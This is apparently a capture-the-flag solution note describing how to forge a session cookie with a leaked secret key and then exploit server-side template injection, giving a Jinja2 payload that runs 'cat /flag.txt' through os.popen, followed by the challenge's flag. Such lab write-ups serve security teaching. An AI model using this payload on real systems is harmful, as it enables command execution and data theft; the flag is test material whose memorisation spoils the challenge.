## how to solve

download the forge_cookie.py
get the secret key in /dev-notes
add the secret key in forge_cookie.py
copy the generated cookie
go to inspect element
    / storage
    / cookies
    / add cookies
    / name = session
    / value = (generated cookie from the python script)
    
ssti
now test it first with
 / {{ 7 * 7 }} should return 49
 / now to read the flag, use
    / {{ lipsum.__globals__.os.popen('cat /flag.txt').read() }}
    
flag should be: H4Perps{welcome_to_zenkis_world} 
